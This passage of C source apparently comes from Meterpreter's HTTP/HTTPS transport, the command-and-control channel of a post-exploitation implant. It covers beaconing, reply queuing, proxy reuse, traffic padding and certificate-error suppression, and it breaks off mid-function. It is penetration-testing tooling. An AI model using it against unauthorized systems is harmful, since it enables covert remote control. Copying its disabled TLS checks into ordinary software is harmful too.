/*!
 * @file server_transport_http.c
 * @remark This file doesn't use precompiled headers because metsrv.h includes a bunch of
 *         of definitions that clash with those found in winhttp.h. Hooray Win32 API. I hate you.
 */
#include <winsock2.h>
#include <windows.h>
#include <winhttp.h>
#include "metsrv.h"
#include "server_transport_wininet.h"
#include "packet_encryption.h"
#include "pivot_packet_dispatch.h"
#include "server_http_utils.h"

#ifdef DEBUGTRACE
#define DBG_PRINT_OPTIONS(t, o) debug_print_http_options(t, o)
#else
#define DBG_PRINT_OPTIONS(t, o)
#endif

// Async mode helpers (defined in core_async.c)
extern BOOL async_in_work_hours(HttpTransportContext* ctx);
extern DWORD async_calculate_sleep_ms(HttpTransportContext* ctx);
extern BOOL async_lease_is_active(HttpTransportContext* ctx);

// Bound retained replies when a failed POST cannot make progress. Include the
// worker's current reply so shifting the failed head cannot bypass these limits.
#define ASYNC_HTTP_MAX_RESPONSES 128
#define ASYNC_HTTP_MAX_RESPONSE_BYTES (16 * 1024 * 1024)
// A reply's retry lifetime starts at enqueue and is never renewed by a mode
// transition. A synchronous HTTP call must keep its buffer valid until return.
#define ASYNC_HTTP_RESPONSE_LIFETIME_MS (5 * 60 * 1000)

typedef struct _AsyncHttpResponse
{
	LPBYTE buffer;
	DWORD length;
	BOOL queued;
	DWORD queued_at;
} AsyncHttpResponse;

static DWORD transmit_http_response(HttpTransportContext* ctx, LPBYTE encodedPacket, DWORD encodedPacketLength);
static VOID http_context_free(HttpTransportContext* ctx);

static BOOL async_http_response_expired(AsyncHttpResponse* response)
{
	return (DWORD)(GetTickCount() - response->queued_at) >= ASYNC_HTTP_RESPONSE_LIFETIME_MS;
}

BOOL async_http_command_acquire(Remote* remote, HttpTransportContext** context)
{
	BOOL admitted = FALSE;
	*context = NULL;

	lock_acquire(remote->lock);
	if (remote->transport != NULL)
	{
		admitted = TRUE;
		if (remote->transport->type & METERPRETER_TRANSPORT_HTTP)
		{
			admitted = FALSE;
			HttpTransportContext* ctx = (HttpTransportContext*)remote->transport->ctx;
			lock_acquire(ctx->async_response_queue->lock);
			if (!ctx->async_response_stopping && !ctx->async_response_destroying)
			{
				// Retain HTTP handlers even before async mode is enabled, including its enable command.
				InterlockedIncrement(&ctx->async_active_commands);
				*context = ctx;
				admitted = TRUE;
			}
			lock_release(ctx->async_response_queue->lock);
		}
	}
	lock_release(remote->lock);
	return admitted;
}

VOID async_http_command_complete(HttpTransportContext* ctx)
{
	if (ctx == NULL)
	{
		return;
	}

	lock_acquire(ctx->async_response_queue->lock);
	InterlockedDecrement(&ctx->async_active_commands);
	if (ctx->async_response_wake_event != NULL)
	{
		event_signal(ctx->async_response_wake_event);
	}
	BOOL destroy = ctx->async_response_destroying && ctx->async_active_commands == 0;
	lock_release(ctx->async_response_queue->lock);
	if (destroy)
	{
		http_context_free(ctx);
	}
}

static VOID async_http_response_free(HttpTransportContext* ctx, AsyncHttpResponse* response)
{
	if (response != NULL)
	{
		if (response->queued)
		{
			lock_acquire(ctx->async_response_queue->lock);
			ctx->async_response_count--;
			ctx->async_response_bytes -= response->length;
			lock_release(ctx->async_response_queue->lock);
		}
		if (response->buffer != NULL)
		{
			SecureZeroMemory(response->buffer, response->length);
			SAFE_FREE(response->buffer);
		}
		free(response);
	}
}

static DWORD THREADCALL async_http_response_worker(THREAD* thread)
{
	HttpTransportContext* ctx = (HttpTransportContext*)thread->parameter1;
	AsyncHttpResponse* response = NULL;

	while (TRUE)
	{
		if (event_poll(thread->sigterm, 0))
		{
			break;
		}

		lock_acquire(ctx->async_response_send_lock);
		lock_acquire(ctx->async_response_queue->lock);
		// Leave the worker-owned head in the queue so graceful disable can retain it.
		response = (AsyncHttpResponse*)list_get(ctx->async_response_queue, 0);
		if (response == NULL && ctx->async_response_draining)
		{
			ctx->async_response_draining = FALSE;
			ctx->async_response_worker_running = FALSE;
			lock_release(ctx->async_response_queue->lock);
			lock_release(ctx->async_response_send_lock);
			return ERROR_SUCCESS;
		}
		if (response != NULL && async_http_response_expired(response))
		{
			dprintf("[ASYNC] Expiring an undelivered response");
			list_remove(ctx->async_response_queue, response);
			async_http_response_free(ctx, response);
			lock_release(ctx->async_response_queue->lock);
			lock_release(ctx->async_response_send_lock);
			continue;
		}
		lock_release(ctx->async_response_queue->lock);
		if (response == NULL)
		{
			lock_release(ctx->async_response_send_lock);
			event_poll(ctx->async_response_wake_event, 1000);
			continue;
		}

		DWORD result = transmit_http_response(ctx, response->buffer, response->length);
		DWORD retryWait = 0;
		lock_acquire(ctx->async_response_queue->lock);
		if (result != ERROR_SUCCESS)
		{
			dprintf("[ASYNC] Response transmission failed: %u", result);
		}
		DWORD age = GetTickCount() - response->queued_at;
		if (result == ERROR_SUCCESS || ctx->async_response_draining || age >= ASYNC_HTTP_RESPONSE_LIFETIME_MS)
		{
			// Graceful disable tries each retained reply once; a failed head must
			// not prevent an independent queued reply from being delivered.
			list_remove(ctx->async_response_queue, response);
			async_http_response_free(ctx, response);
		}
		else
		{
			retryWait = min(1000, ASYNC_HTTP_RESPONSE_LIFETIME_MS - age);
		}
		lock_release(ctx->async_response_queue->lock);
		lock_release(ctx->async_response_send_lock);
		if (retryWait != 0 && event_poll(thread->sigterm, retryWait))
		{
			break;
		}
	}

	lock_acquire(ctx->async_response_queue->lock);
	ctx->async_response_worker_running = FALSE;
	lock_release(ctx->async_response_queue->lock);
	return ERROR_SUCCESS;
}

BOOL async_http_response_queue_start(HttpTransportContext* ctx)
{
	lock_acquire(ctx->async_response_queue->lock);
	if (ctx->async_response_stopping || ctx->async_response_destroying)
	{
		lock_release(ctx->async_response_queue->lock);
		return FALSE;
	}
	if (ctx->async_response_worker_running)
	{
		ctx->async_response_queueing = TRUE;
		ctx->async_response_draining = FALSE;
		lock_release(ctx->async_response_queue->lock);
		return TRUE;
	}

	if (ctx->async_response_thread != NULL)
	{
		thread_join(ctx->async_response_thread);
		thread_destroy(ctx->async_response_thread);
		ctx->async_response_thread = NULL;
	}
	if (ctx->async_response_wake_event == NULL)
	{
		ctx->async_response_wake_event = event_create();
	}
	ctx->async_response_thread = thread_create(async_http_response_worker, ctx, NULL, NULL);
	if (ctx->async_response_wake_event == NULL || ctx->async_response_thread == NULL)
	{
		if (ctx->async_response_thread != NULL)
		{
			thread_destroy(ctx->async_response_thread);
			ctx->async_response_thread = NULL;
		}
		if (ctx->async_response_wake_event != NULL)
		{
			event_destroy(ctx->async_response_wake_event);
			ctx->async_response_wake_event = NULL;
		}
		lock_release(ctx->async_response_queue->lock);
		return FALSE;
	}

	ctx->async_response_queueing = TRUE;
	ctx->async_response_worker_running = TRUE;
	ctx->async_response_draining = FALSE;
	if (!thread_run(ctx->async_response_thread))
	{
		ctx->async_response_queueing = FALSE;
		ctx->async_response_worker_running = FALSE;
		thread_destroy(ctx->async_response_thread);
		ctx->async_response_thread = NULL;
		event_destroy(ctx->async_response_wake_event);
		ctx->async_response_wake_event = NULL;
		lock_release(ctx->async_response_queue->lock);
		return FALSE;
	}

	lock_release(ctx->async_response_queue->lock);
	return TRUE;
}

VOID async_http_response_queue_stop(HttpTransportContext* ctx, BOOL drain)
{
	AsyncHttpResponse* response = NULL;

	lock_acquire(ctx->async_response_queue->lock);
	ctx->async_response_stopping = TRUE;
	ctx->async_response_queueing = FALSE;
	ctx->async_response_draining = drain && ctx->async_response_worker_running;
	ctx->async_mode = FALSE;
	ctx->async_poll_interval = 0;
	ctx->async_poll_jitter = 0;
	ctx->async_work_start = 0;
	ctx->async_work_end = 0;
	ctx->async_work_days = 0;
	ctx->async_lease_active = FALSE;
	ctx->async_lease_ttl = 0;
	ctx->async_lease_deadline_ticks = 0;
	if (ctx->async_wake_event != NULL)
	{
		met_api->win_api.kernel32.SetEvent(ctx->async_wake_event);
	}
	if (ctx->async_response_thread != NULL)
	{
		if (!drain)
		{
			thread_sigterm(ctx->async_response_thread);
		}
		event_signal(ctx->async_response_wake_event);
	}
	lock_release(ctx->async_response_queue->lock);
	if (drain)
	{
		return;
	}
	if (ctx->async_response_thread != NULL)
	{
		thread_join(ctx->async_response_thread);
		thread_destroy(ctx->async_response_thread);
		ctx->async_response_thread = NULL;
	}

	// Keep the queue and wake event with the retained context for late completion.
	lock_acquire(ctx->async_response_queue->lock);
	if (ctx->async_response_count != 0)
	{
		dprintf("[ASYNC] Cancelling %u queued responses while stopping async delivery", ctx->async_response_count);
	}
	while ((response = (AsyncHttpResponse*)list_shift(ctx->async_response_queue)) != NULL)
	{
		async_http_response_free(ctx, response);
	}
	lock_release(ctx->async_response_queue->lock);
}

/*!
 * @brief Prepare a winHTTP request with the given context.
 * @param ctx Pointer to the HTTP transport context to prepare the request from.
 * @param isGet Indication of whether this request is a GET request, otherwise POST is used.
 * @param direction String representing the direction of the communications (for debug).
 * @return An Internet request handle.
 */
static HINTERNET get_request_winhttp(HttpTransportContext *ctx, BOOL isGet, const char *direction)
{
	HINTERNET hReq = NULL;
	DWORD flags = WINHTTP_FLAG_BYPASS_PROXY_CACHE;

	if (ctx->ssl)
	{
		flags |= WINHTTP_FLAG_SECURE;
		dprintf("[%s] Setting secure flag..", direction);
	}

	HttpConnection* conn = isGet ? &ctx->get_connection : &ctx->post_connection;

	PWSTR uri = generate_uri(ctx, conn);

	vdprintf("[%s] opening request on connection %x to %S", direction, conn->connection, uri);
	hReq = met_api->win_api.winhttp.WinHttpOpenRequest(conn->connection, isGet ? L"GET" : L"POST", uri, NULL, NULL, NULL, flags);

	free(uri);

	if (hReq == NULL)
	{
		dprintf("[%s] Failed WinHttpOpenRequest: %u", direction, GetLastError());
		SetLastError(ERROR_NOT_FOUND);
		return NULL;
	}

	// if no proxy is set, we should look to see if we can (and should) use the system
	// proxy settings for the given user.
	if (!ctx->proxy)
	{
		if (!ctx->proxy_configured)
		{
			WINHTTP_CURRENT_USER_IE_PROXY_CONFIG ieConfig = { 0 };
			if (met_api->win_api.winhttp.WinHttpGetIEProxyConfigForCurrentUser(&ieConfig))
			{
				dprintf("[PROXY] Got IE configuration");
				dprintf("[PROXY] AutoDetect: %s", ieConfig.fAutoDetect ? "yes" : "no");
				dprintf("[PROXY] Auto URL: %S", ieConfig.lpszAutoConfigUrl);
				dprintf("[PROXY] Proxy: %S", ieConfig.lpszProxy);
				dprintf("[PROXY] Proxy Bypass: %S", ieConfig.lpszProxyBypass);

				if (ieConfig.lpszAutoConfigUrl || ieConfig.fAutoDetect)
				{
					WINHTTP_AUTOPROXY_OPTIONS autoProxyOpts = { 0 };
					WINHTTP_PROXY_INFO proxyInfo = { 0 };

					if (ieConfig.fAutoDetect)
					{
						dprintf("[PROXY] IE config set to autodetect with DNS or DHCP");

						autoProxyOpts.dwFlags = WINHTTP_AUTOPROXY_AUTO_DETECT;
						autoProxyOpts.dwAutoDetectFlags = WINHTTP_AUTO_DETECT_TYPE_DHCP | WINHTTP_AUTO_DETECT_TYPE_DNS_A;
						autoProxyOpts.lpszAutoConfigUrl = 0;
					}
					else if (ieConfig.lpszAutoConfigUrl)
					{
						dprintf("[PROXY] IE config set to autodetect with URL %S", ieConfig.lpszAutoConfigUrl);

						autoProxyOpts.dwFlags = WINHTTP_AUTOPROXY_CONFIG_URL;
						autoProxyOpts.dwAutoDetectFlags = 0;
						autoProxyOpts.lpszAutoConfigUrl = ieConfig.lpszAutoConfigUrl;
					}
					autoProxyOpts.fAutoLogonIfChallenged = TRUE;

					if (met_api->win_api.winhttp.WinHttpGetProxyForUrl(conn->internet, ctx->url, &autoProxyOpts, &proxyInfo))
					{
						ctx->proxy_for_url = calloc(1, sizeof(WINHTTP_PROXY_INFO));
						memcpy(ctx->proxy_for_url, &proxyInfo, sizeof(WINHTTP_PROXY_INFO));
					}
				}
				else if (ieConfig.lpszProxy)
				{
					WINHTTP_PROXY_INFO* proxyInfo = (WINHTTP_PROXY_INFO*)calloc(1, sizeof(WINHTTP_PROXY_INFO));
					ctx->proxy_for_url = proxyInfo;

					dprintf("[PROXY] IE config set to proxy %S with bypass %S", ieConfig.lpszProxy, ieConfig.lpszProxyBypass);

					proxyInfo->dwAccessType = WINHTTP_ACCESS_TYPE_NAMED_PROXY;
					proxyInfo->lpszProxy = ieConfig.lpszProxy;
					proxyInfo->lpszProxyBypass = ieConfig.lpszProxyBypass;

					// stop the cleanup code from removing these as we're using them behind the scenes and they will
					// be freed later instead.
					ieConfig.lpszProxy = NULL;
					ieConfig.lpszProxyBypass = NULL;;
				}

				if (ieConfig.lpszAutoConfigUrl)
				{
					met_api->win_api.kernel32.GlobalFree(ieConfig.lpszAutoConfigUrl);
				}
				if (ieConfig.lpszProxy)
				{
					met_api->win_api.kernel32.GlobalFree(ieConfig.lpszProxy);
				}
				if (ieConfig.lpszProxyBypass)
				{
					met_api->win_api.kernel32.GlobalFree(ieConfig.lpszProxyBypass);
				}
			}

			// mark as "configured" so we don't attempt to do this horrible PoS mess again.
			ctx->proxy_configured = TRUE;
		}

		if (ctx->proxy_for_url &&
			!met_api->win_api.winhttp.WinHttpSetOption(hReq, WINHTTP_OPTION_PROXY, ctx->proxy_for_url, sizeof(WINHTTP_PROXY_INFO)))
		{
			dprintf("[%s] Unable to set proxy options: %u", GetLastError());
		}
	}
	else
	{
		if (ctx->proxy_user)
		{
			dprintf("[%s] Setting proxy username to %S", direction, ctx->proxy_user);
			if (!met_api->win_api.winhttp.WinHttpSetOption(hReq, WINHTTP_OPTION_PROXY_USERNAME, ctx->proxy_user, (DWORD)(wcslen(ctx->proxy_user))))
			{
				dprintf("[%s] Failed to set username %u", direction, GetLastError());
			}
		}
		if (ctx->proxy_pass)
		{
			dprintf("[%s] Setting proxy password to %S", direction, ctx->proxy_pass);
			if (!met_api->win_api.winhttp.WinHttpSetOption(hReq, WINHTTP_OPTION_PROXY_PASSWORD, ctx->proxy_pass, (DWORD)(wcslen(ctx->proxy_pass))))
			{
				dprintf("[%s] Failed to set password %u", direction, GetLastError());
			}
		}
	}

	if (ctx->ssl)
	{
		flags = SECURITY_FLAG_IGNORE_UNKNOWN_CA
			| SECURITY_FLAG_IGNORE_CERT_DATE_INVALID
			| SECURITY_FLAG_IGNORE_CERT_CN_INVALID
			| SECURITY_FLAG_IGNORE_CERT_WRONG_USAGE;
		if (!met_api->win_api.winhttp.WinHttpSetOption(hReq, WINHTTP_OPTION_SECURITY_FLAGS, &flags, sizeof(flags)))
		{
			dprintf("[%s] failed to set the security flags on the request", direction);
		}
	}

	return hReq;
}

/*
 * @brief Wrapper around WinHTTP-specific request handle closing functionality.
 * @param hReq HTTP request handle.
 * @return An indication of the result of sending the request.
 */
static BOOL close_request_winhttp(HANDLE hReq)
{
	return met_api->win_api.winhttp.WinHttpCloseHandle(hReq);
}

/*!
 * @brief Wrapper around WinHTTP-specific response data reading functionality.
 * @param hReq HTTP request handle.
 * @param buffer Pointer to the data buffer.
 * @param bytesToRead The number of bytes to read.
 * @param bytesRead The number of bytes actually read.
 * @return An indication of the result of sending the request.
 */
static BOOL read_response_winhttp(HANDLE hReq, LPVOID buffer, DWORD bytesToRead, LPDWORD bytesRead)
{
	return met_api->win_api.winhttp.WinHttpReadData(hReq, buffer, bytesToRead, bytesRead);
}

/*
 * @brief Write a given payload to an open outbound HTTP request.
 * @param hReq Handle to the open HTTP request.
 * @param buffer Pointer to a buffer containing the data. Can be NULL.
 * @param size Number of bytes to write from the \c buffer memory location.
 * @return Indication of success/failure.
 * @details This helper function is used to write data to outbound requests in batches, and is
 * useful for when there are payload prefixes and suffixes in use. It can be called with
 * \c NULL pointers and \c 0 size values so that the caller doesn't have to check for the
 * validity of data sources.
 */
static BOOL write_to_request(HANDLE hReq, LPVOID buffer, DWORD size)
{
	while (buffer != NULL && size > 0)
	{
		LPBYTE data = (LPBYTE)buffer;
		DWORD written = 0;
		dprintf("[WINHTTP] writing data to request. %u (0x%x) from %p", size, size, data + written);
		if (!met_api->win_api.winhttp.WinHttpWriteData(hReq, data + written, size, &written))
		{
			return FALSE;
		}
		size -= written;
	}
	return TRUE;
}

/*!
 * @brief Wrapper around WinHTTP-specific sending functionality.
 * @param ctx Pointer to the current HTTP transport context.
 * @param hReq HTTP request handle.
 * @param conn Pointer to the GET/POST connection config.
 * @param buffer Pointer to the buffer to receive the data.
 * @param size Buffer size.
 * @return An indication of the result of sending the request.
 */
static BOOL send_request_winhttp(HttpTransportContext* ctx, HANDLE hReq, HttpConnection* conn, LPVOID buffer, DWORD size)
{
	BOOL result = FALSE;

	PWSTR headers = generate_headers(ctx, conn);
	DWORD headerLength = headers == NULL ? 0 : -1L;

	DWORD totalSize = size + conn->options.payload_prefix_size + conn->options.payload_suffix_size;

	// Start a request without including any data
	if (met_api->win_api.winhttp.WinHttpSendRequest(hReq, headers, headerLength, NULL, 0, totalSize, 0))
	{
		dprintf("[WINHTTP] Sending prefix");
		// Then write the prefix first
		if (write_to_request(hReq, conn->options.payload_prefix, conn->options.payload_prefix_size))
		{
			dprintf("[WINHTTP] Sending payload");
			// .. then the body
			if (write_to_request(hReq, buffer, size))
			{
				dprintf("[WINHTTP] Sending suffix");
				// .. then the suffix
				result = write_to_request(hReq, conn->options.payload_suffix, conn->options.payload_suffix_size);
			}
		}
	}
	else
	{
		dprintf("[WINHTTP] WinHttpSendRequestFailed: %u 0x%x", GetLastError(), GetLastError());
	}

	SAFE_FREE(headers);

	return result;
}

/*!
 * @brief Wrapper around WinHTTP-specific receiving functionality.
 * @param hReq HTTP request handle.
 * @return An indication of the result of receiving the request.
 */
static BOOL receive_response_winhttp(HANDLE hReq)
{
	return met_api->win_api.winhttp.WinHttpReceiveResponse(hReq, NULL);
}

/*!
 * @brief Wrapper around WinHTTP-specific request response validation.
 * @param hReq HTTP request handle.
 * @param ctx The HTTP transport context.
 * @param contentLength Pointer to a DWORD receiving the content length of the response.
 * @return An indication of the result of getting a response.
 */
static DWORD validate_response_winhttp(HANDLE hReq, HttpTransportContext* ctx, LPDWORD contentLength)
{
	DWORD statusCode;
	DWORD statusCodeSize = sizeof(statusCode);
	vdprintf("[PACKET RECEIVE WINHTTP] Getting the result code...");
	if (met_api->win_api.winhttp.WinHttpQueryHeaders(hReq, WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER, WINHTTP_HEADER_NAME_BY_INDEX, &statusCode, &statusCodeSize, WINHTTP_NO_HEADER_INDEX))
	{
		vdprintf("[PACKET RECEIVE WINHTTP] Returned status code is %d", statusCode);

		// did the request succeed?
		if (statusCode != 200)
		{
			// There are a few reasons why this could fail, including proxy related stuff.
			// If we fail, we're going to fallback to WinINET and see if that works instead.
			// there could be a number of reasons for failure, but we're only going to try
			// to handle the case where proxy authentication fails. We'll indicate failure and
			// let the switchover happen for us.

			// However, we won't do this in the case where cert hash verification is turned on,
			// because we don't want to expose people to MITM if they've explicitly asked us not
			// to.
			if (ctx->cert_hash == NULL && statusCode == 407)
			{
				return ERROR_WINHTTP_CANNOT_CONNECT;
			}

			// indicate something is up.
			return ERROR_BAD_CONFIGURATION;
		}
	}
	else
	{
		vdprintf("[PACKET RECEIVE WINHTTP] Getting result code failed: %u 0x%x", GetLastError(), GetLastError());
	}

	if (ctx->cert_hash != NULL)
	{
		vdprintf("[PACKET RECEIVE WINHTTP] validating certificate hash");
		PCERT_CONTEXT pCertContext = NULL;
		DWORD dwCertContextSize = sizeof(pCertContext);

		if (!met_api->win_api.winhttp.WinHttpQueryOption(hReq, WINHTTP_OPTION_SERVER_CERT_CONTEXT, &pCertContext, &dwCertContextSize))
		{
			dprintf("[PACKET RECEIVE WINHTTP] Failed to get the certificate context: %u", GetLastError());
			return ERROR_WINHTTP_SECURE_INVALID_CERT;
		}

		DWORD dwHashSize = 20;
		BYTE hash[20];
		if (!met_api->win_api.crypt32.CertGetCertificateContextProperty(pCertContext, CERT_SHA1_HASH_PROP_ID, hash, &dwHashSize))
		{
			dprintf("[PACKET RECEIVE WINHTTP] Failed to get the certificate hash: %u", GetLastError());
			return ERROR_WINHTTP_SECURE_INVALID_CERT;
		}

		if (memcmp(hash, ctx->cert_hash, CERT_HASH_SIZE) != 0)
		{
			dprintf("[SERVER] Server hash set to: %02x%02x%02x%02x%02x%02x%02x%02x%02x%02x%02x%02x%02x%02x%02x%02x%02x%02x%02x%02x",
				hash[0], hash[1], hash[2], hash[3], hash[4], hash[5], hash[6], hash[7], hash[8], hash[9], hash[10],
				hash[11], hash[12], hash[13], hash[14], hash[15], hash[16], hash[17], hash[18], hash[19]);

			dprintf("[PACKET RECEIVE WINHTTP] Certificate hash doesn't match, bailing out");
			return ERROR_WINHTTP_SECURE_INVALID_CERT;
		}
	}

	// if we get here, then we should be good to look at the content length
	DWORD size = sizeof(DWORD);

	if (!met_api->win_api.winhttp.WinHttpQueryHeaders(hReq, WINHTTP_QUERY_CONTENT_LENGTH | WINHTTP_QUERY_FLAG_NUMBER,
		WINHTTP_HEADER_NAME_BY_INDEX, contentLength, &size, WINHTTP_NO_HEADER_INDEX))
	{
		return GetLastError();
	}

	return ERROR_SUCCESS;
}

/*!
 * @brief Transmit a packet via HTTP(s) using winhttp _and_ destroy it.
 * @param remote Pointer to the \c Remote instance.
 * @param packet Pointer to the \c Packet that is to be sent.
 * @return An indication of the result of processing the transmission request.
 */
static DWORD transmit_http_response(HttpTransportContext* ctx, LPBYTE encodedPacket, DWORD encodedPacketLength)
{
	DWORD dwResult = ERROR_SUCCESS;
	HINTERNET hReq = NULL;
	BOOL res;

	lock_acquire(ctx->async_response_send_lock);
	lock_acquire(ctx->async_response_queue->lock);
	BOOL stopping = ctx->async_response_stopping;
	lock_release(ctx->async_response_queue->lock);
	if (stopping)
	{
		lock_release(ctx->async_response_send_lock);
		return ERROR_OPERATION_ABORTED;
	}
	do
	{
		hReq = ctx->create_req(ctx, FALSE, "PACKET TRANSMIT");
		if (hReq == NULL)
		{
			BREAK_ON_ERROR("[PACKET TRANSMIT HTTP] Failed create_req");
		}

		dprintf("[PACKET TRANSMIT HTTP] Request created, sending via POST");
		res = ctx->send_req(ctx, hReq, &ctx->post_connection, encodedPacket, encodedPacketLength);
		if (!res)
		{
			BREAK_ON_ERROR("[PACKET TRANSMIT HTTP] Failed send_req");
		}

		dprintf("[PACKET TRANSMIT HTTP] request sent.. apparently");

		res = ctx->receive_response(hReq);
		if (!res)
		{
			BREAK_ON_ERROR("[PACKET TRANSMIT HTTP] Failed receive_response");
		}

		dprintf("[PACKET TRANSMIT HTTP] response received. Apparently. %u", GetLastError());

	} while(0);

	if (hReq != NULL)
	{
		ctx->close_req(hReq);
	}
	lock_release(ctx->async_response_send_lock);
	return dwResult;
}

static DWORD packet_transmit_http(Remote *remote, LPBYTE rawPacket, DWORD rawPacketLength)
{
	DWORD dwResult = ERROR_SUCCESS;
	LPBYTE encodedPacket = NULL;
	DWORD encodedPacketLength = 0;
	BOOL queueLockHeld = TRUE;

	lock_acquire(remote->lock);
	HttpTransportContext* ctx = (HttpTransportContext*)remote->transport->ctx;
	lock_acquire(ctx->async_response_queue->lock);
	if (ctx->async_response_stopping)
	{
		lock_release(ctx->async_response_queue->lock);
		lock_release(remote->lock);
		return ERROR_OPERATION_ABORTED;
	}
	BOOL freeEncodedPacket = encode_raw_packet(ctx, rawPacket, rawPacketLength, &encodedPacket, &encodedPacketLength);

	if (ctx->async_response_queueing)
	{
		if (ctx->async_response_count >= ASYNC_HTTP_MAX_RESPONSES
			|| encodedPacketLength > ASYNC_HTTP_MAX_RESPONSE_BYTES
			|| ctx->async_response_bytes > ASYNC_HTTP_MAX_RESPONSE_BYTES - encodedPacketLength)
		{
			dprintf("[ASYNC] Response queue limit reached, refusing another response");
			dwResult = ERROR_NOT_ENOUGH_QUOTA;
			goto out;
		}
		AsyncHttpResponse* response = (AsyncHttpResponse*)calloc(1, sizeof(AsyncHttpResponse));
		if (response == NULL)
		{
			dwResult = ERROR_NOT_ENOUGH_MEMORY;
		}
		else
		{
			response->buffer = (LPBYTE)malloc(encodedPacketLength);
			if (response->buffer == NULL)
			{
				async_http_response_free(ctx, response);
				dwResult = ERROR_NOT_ENOUGH_MEMORY;
			}
			else
			{
				memcpy(response->buffer, encodedPacket, encodedPacketLength);
				response->length = encodedPacketLength;
				response->queued_at = GetTickCount();
				if (list_push(ctx->async_response_queue, response))
				{
					response->queued = TRUE;
					ctx->async_response_count++;
					ctx->async_response_bytes += encodedPacketLength;
					event_signal(ctx->async_response_wake_event);
				}
				else
				{
					async_http_response_free(ctx, response);
					dwResult = ERROR_NOT_ENOUGH_MEMORY;
				}
			}
		}
	}
	else
	{
		lock_release(ctx->async_response_queue->lock);
		queueLockHeld = FALSE;
		dwResult = transmit_http_response(ctx, encodedPacket, encodedPacketLength);
	}

out:
	if (freeEncodedPacket)
	{
		SAFE_FREE(encodedPacket);
	}

	if (queueLockHeld)
	{
		lock_release(ctx->async_response_queue->lock);
	}
	lock_release(remote->lock);
	return dwResult;
}

/*!
 * @brief Receive a new packet via one of the HTTP libs (WinInet or WinHTTP).
 * @param remote Pointer to the \c Remote instance.
 * @param packet Pointer to a pointer that will receive the \c Packet data.
 * @return An indication of the result of processing the transmission request.
 */
static DWORD packet_receive_http(Remote *remote, Packet **packet)
{
	DWORD result = ERROR_SUCCESS;
	HINTERNET hReq = NULL;
	LPBYTE body = NULL;
	LPBYTE packetData = NULL;
	DWORD packetDataSize = 0;
	BOOL freePacketData = FALSE;
	HttpTransportContext* ctx = (HttpTransportContext*)remote->transport->ctx;
	DWORD retries = 5;
	BOOL remoteLockHeld = FALSE;

	if (!ctx->async_response_queueing)
	{
		lock_acquire(remote->lock);
		remoteLockHeld = TRUE;
	}

	hReq = ctx->create_req(ctx, TRUE, "PACKET RECEIVE");
	if (hReq == NULL)
	{
		result = GetLastError();
		goto out;
	}

	vdprintf("[PACKET RECEIVE HTTP] sending GET");

	if (!ctx->send_req(ctx, hReq, &ctx->get_connection, NULL, 0))
	{
		dprintf("[PACKET RECEIVE HTTP] Failed send_req: %d %d", GetLastError(), met_api->win_api.ws2_32.WSAGetLastError());
		result = ERROR_NOT_FOUND;
		goto out;
	}

	vdprintf("[PACKET RECEIVE HTTP] Waiting to see the response ...");
	if (ctx->receive_response && !ctx->receive_response(hReq))
	{
		vdprintf("[PACKET RECEIVE] Failed receive: %d", GetLastError());
		result = ERROR_NOT_FOUND;
		goto out;
	}

	DWORD contentLength = 0;
	result = ctx->validate_response(hReq, ctx, &contentLength);
	if (result != ERROR_SUCCESS)
	{
		vdprintf("[PACKET RECEIVE] Validation failed: %d", result);
		goto out;
	}
	dprintf("[PACKET RECEIVE] Response is valid, content length is: %d", contentLength);

	if (contentLength == 0)
	{
		dprintf("[PACKET RECEIVE] No data in body, bailing out");
		result = ERROR_EMPTY;
		goto out;
	}

	DWORD bytesRead = 0;
	DWORD bytesTotal = 0;
	body = (LPBYTE)calloc(contentLength, sizeof(BYTE));
	if (body == NULL)
	{
		result = ERROR_NOT_ENOUGH_MEMORY;
		goto out;
	}
	while (bytesTotal < contentLength && retries > 0)
	{
		dprintf("[PACKET RECEIVE] Trying to read bytes: %d", contentLength - bytesTotal);

		if (!ctx->read_response(hReq, body + bytesTotal, contentLength - bytesTotal, &bytesRead))
		{
			dprintf("[PACKET RECEIVE HTTP] Failed read_response: %d", GetLastError());
			result = ERROR_NOT_FOUND;
			goto out;
		}

		if (bytesRead == 0)
		{
			--retries;
			continue;
		}
		bytesTotal += bytesRead;
	}

	if (bytesTotal != contentLength)
	{
		vdprintf("[PACKET RECEIVE] Failed read response: %d", GetLastError());
		result = ERROR_NOT_FOUND;
		goto out;
	}

	dprintf("[PACKET RECEIVE HTTP] Content has been read.");

	// if there's data to skip at the start of the response, move the packet data
	// to the front of the buffer
	UINT skipCount = ctx->get_connection.options.payload_prefix_skip;
	if (skipCount == 0)
	{
		skipCount = ctx->default_options.payload_prefix_skip;
	}
	dprintf("[PACKET RECEIVE HTTP] Skipping prefix bytes: %d", skipCount);
	if (skipCount > 0)
	{
		if (skipCount >= contentLength)
		{
			dprintf("[PACKET RECEIVE] No data in body after prefix skip, bailing out");
			result = ERROR_EMPTY;
			goto out;
		}
		memmove_s(body, contentLength, body + skipCount, contentLength - skipCount);
		contentLength -= skipCount;
	}

	// Then adjust the length to consider based on the suffix skip
	skipCount = ctx->get_connection.options.payload_suffix_skip;
	if (skipCount == 0)
	{
		skipCount = ctx->default_options.payload_suffix_skip;
	}
	dprintf("[PACKET RECEIVE HTTP] Skipping suffix bytes: %d", skipCount);
	if (skipCount >= contentLength)
	{
		dprintf("[PACKET RECEIVE] No data in body after suffix skip, bailing out");
		result = ERROR_EMPTY;
		goto out;
	}
	contentLength -= skipCount;

	if (contentLength == 0)
	{
		// After stripping our prefix/suffix, we have nothing left.
		dprintf("[PACKET RECEIVE] No data in body post-skipping, bailing out");
		result = ERROR_EMPTY;
		goto out;
	}

	// The packet data has been read, but could be encoded based on the C2, so decode it first
	freePacketData = decode_encoded_packet(ctx, body, contentLength, &packetData, &packetDataSize);
	if (packetDataSize < sizeof(PacketHeader))
	{
		result = ERROR_NOT_FOUND;
		goto out;
	}

	// We're now ready to handle the packet directly. Check the header info before we move forward.
	PacketHeader header = *(PacketHeader*)packetData;
	xor_bytes(header.xor_key, (PBYTE)&header + sizeof(header.xor_key), sizeof(header) - sizeof(header.xor_key));

#ifdef DEBUGTRACE
	PUCHAR h = (PUCHAR)&header.session_guid[0];
	dprintf("[HTTP] Packet Session GUID: %02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X",
		h[0], h[1], h[2], h[3], h[4], h[5], h[6], h[7], h[8], h[9], h[10], h[11], h[12], h[13], h[14], h[15]);
#endif

	if (is_null_guid(header.session_guid) || memcmp(remote->session_guid, header.session_guid, sizeof(header.session_guid)) == 0)
	{
